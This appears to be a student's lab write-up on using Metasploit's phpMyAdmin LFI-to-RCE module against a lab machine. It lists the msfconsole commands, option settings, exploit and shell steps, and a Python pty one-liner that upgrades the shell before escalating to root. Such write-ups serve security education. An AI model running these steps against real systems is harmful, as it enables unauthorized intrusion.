In this lab, we explored how to use Metasploit to automatically complete activities previously done by hand.

# Notes
(**NOTE:** These notes walk through the steps taken to use Metasploit on Nancurinir with specific information, like using ```set```, highlighted.)

First I researched what exploit I can use to exploit phpMyAdmin due to already knowing it is vulnerable/it being a identifying piece of information on the machine. After researching, I found the following Metasploit module able to be used:  
![image](https://user-images.githubusercontent.com/71083461/203614825-36592bde-9fca-4ea0-a80d-481c8aa71489.png)  
https://www.rapid7.com/db/modules/exploit/multi/http/phpmyadmin_lfi_rce/  

With this I load up a terminal on Kali and loaded the exploit with the commands (screenshot as example):
* ```sudo msfconsole```  

(THEN ONCE IN METASPLOIT)  

* ```use exploit/multi/http/phpmyadmin_lfi_rce```  

![image](https://user-images.githubusercontent.com/71083461/203616139-a605a239-80e0-492e-bc45-68ecd6340ebe.png)

I then useed the following command to see all the options I had to set for the payload (screenshot as example):
* ```options```  

![image](https://user-images.githubusercontent.com/71083461/203616394-57e856ac-9c65-4b6c-b7e6-ef27d98648d2.png)

Knowing the necessary information that needed to be set, I would use a series of ```set``` commands to set the necessary configurations (based on the descriptions), as an example:
* ```set PASSWORD shallnotpass```

Below is are screenshots of me setting all the necessary configurations/what re-running the ```options``` command (excluded the "Exploit target" section ) looks like:  
![image](https://user-images.githubusercontent.com/71083461/203617893-e8081d17-533a-4433-8704-9c60e2cc2930.png)  
![image](https://user-images.githubusercontent.com/71083461/203617947-55102984-3c40-4868-b678-2e19cebec994.png)  



(**NOTE:** I had to set the listening address, ```LHOST```, to ```wg0``` since the target network is being accessed through the Wireguard VPN.)  

I also could have changed the payload information by using the following commands, but for this exploit I did not need to :
* ```show payloads```
* ```select payload {NAME/NUM}```

With everything set I could run the ```exploit``` command to begin the exploit, and then could use the ```shell``` command to access a shell on the target:
* ```exploit```
* ```shell```  

![image](https://user-images.githubusercontent.com/71083461/203618685-cf3599e9-7b7f-4b88-92de-87f3f2245e1b.png)

I then upgraded this shell to a fully interactive one with the following Python command (**NOTE:** On other systems, may be ```python``` instead of ```python3```):
* ```python3 -c 'import pty; pty.spawn("/bin/bash")'```

With this I could escalate to root with known information from exploiting Nancurinir before as seen in the screenshot below:
![image](https://user-images.githubusercontent.com/71083461/203619346-97ec6914-6ea6-4452-91b9-310ceef06f0e.png)

# Reflection
I overall enjoyed working with Metasploit, as it allows certain hacking activities to be performed faster than by hand. I would say that doing it by hand it better for educational value, as with Metasploit you aren't really learning the exploit, your learning Metasploit. Using handcrafted exploits also allows for more maneuverability as you are not restricted by whatever Metasploit module you are using. For my personal uses, I plan to keep using hand crafted exploits if possible, unless a very good Metasploit module has already been created.

# Sources
* https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys/
* https://www.rapid7.com/db/modules/exploit/multi/http/phpmyadmin_lfi_rce/